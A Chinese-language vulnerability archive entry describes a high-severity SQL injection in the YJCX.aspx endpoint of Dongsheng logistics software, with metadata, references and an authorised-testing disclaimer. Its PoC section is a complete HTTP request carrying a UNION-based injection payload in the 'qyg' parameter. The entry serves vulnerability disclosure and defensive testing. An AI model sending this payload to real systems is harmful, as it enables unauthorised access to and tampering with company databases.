---
title: 东胜物流软件 /Areas/Mobile/Views/YunJia/YJCX.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2026-01-16'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/A1qDFp-FDPw2MxVeyVfpAUopZNQM1vWwUGKgclV3paZGwVPJPW5bqnaadAOifjFUUKwlXzRCf32P9_qaz6C5sT6qkTDpcoFk80YAog9EPI_H8HTFeyGSSH44650-pUbuVNcp
references:
- https://www.ddpoc.com/DVB-2025-10321.html
- https://www.wlaqsys.com/archives/12182
- https://cn-sec.com/archives/4661973.html
- https://xvi.vulbox.com/detail/1988872008682835968
- https://mul-e.com/IT-headline-20251124.html
- https://buaq.net/go-375540.html
- https://www.wlaqsys.com/archives/12189
---

# 东胜物流软件 /Areas/Mobile/Views/YunJia/YJCX.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/A1qDFp-FDPw2MxVeyVfpAUopZNQM1vWwUGKgclV3paZGwVPJPW5bqnaadAOifjFUUKwlXzRCf32P9_qaz6C5sT6qkTDpcoFk80YAog9EPI_H8HTFeyGSSH44650-pUbuVNcp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

东胜物流软件是一款致力于为客户提供IT支撑的 SOP，帮助客户大幅提高工作效率，降低各个环节潜在风险的物流软件。东胜物流软件 YJCX.aspx 接口存在SQL注入漏洞。恶意攻击者可以利用该漏洞执行恶意的注入语句，获取敏感数据或篡改数据库

## PoC

```http
GET /Areas/Mobile/Views/YunJia/YJCX.aspx?1=1&qyg=%27%29+AS+ZdUb+WHERE+5550%3D5550+UNION+ALL+SELECT+NULL%2CNULL%2CCHAR%28113%29%2BCHAR%28113%29%2BCHAR%28106%29%2BCHAR%28107%29%2BCHAR%28113%29%2BCHAR%28114%29%2BCHAR%2887%29%2BCHAR%2898%29%2BCHAR%2875%29%2BCHAR%28119%29%2BCHAR%2897%29%2BCHAR%2868%29%2BCHAR%2877%29%2BCHAR%2882%29%2BCHAR%2871%29%2BCHAR%28106%29%2BCHAR%28113%29%2BCHAR%2875%29%2BCHAR%28120%29%2BCHAR%2867%29%2BCHAR%2888%29%2BCHAR%28115%29%2BCHAR%2875%29%2BCHAR%2898%29%2BCHAR%28113%29%2BCHAR%2885%29%2BCHAR%2879%29%2BCHAR%28100%29%2BCHAR%28107%29%2BCHAR%2878%29%2BCHAR%28115%29%2BCHAR%2872%29%2BCHAR%28100%29%2BCHAR%28112%29%2BCHAR%2884%29%2BCHAR%2877%29%2BCHAR%28102%29%2BCHAR%2865%29%2BCHAR%2872%29%2BCHAR%28111%29%2BCHAR%2866%29%2BCHAR%2898%29%2BCHAR%28114%29%2BCHAR%2872%29%2BCHAR%28105%29%2BCHAR%28113%29%2BCHAR%28118%29%2BCHAR%28107%29%2BCHAR%28112%29%2BCHAR%28113%29%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL--+qtGu&xhg=&cgs=&ksrq=&jsrq= HTTP/1.1
```

独立文件：[`pocs/2026/2026_东胜物流软件-areas-mobile-views-yunjia-yjcx-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_东胜物流软件-areas-mobile-views-yunjia-yjcx-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://www.ddpoc.com/DVB-2025-10321.html
- https://www.wlaqsys.com/archives/12182
- https://cn-sec.com/archives/4661973.html
- https://xvi.vulbox.com/detail/1988872008682835968
- https://mul-e.com/IT-headline-20251124.html
- https://buaq.net/go-375540.html
- https://www.wlaqsys.com/archives/12189
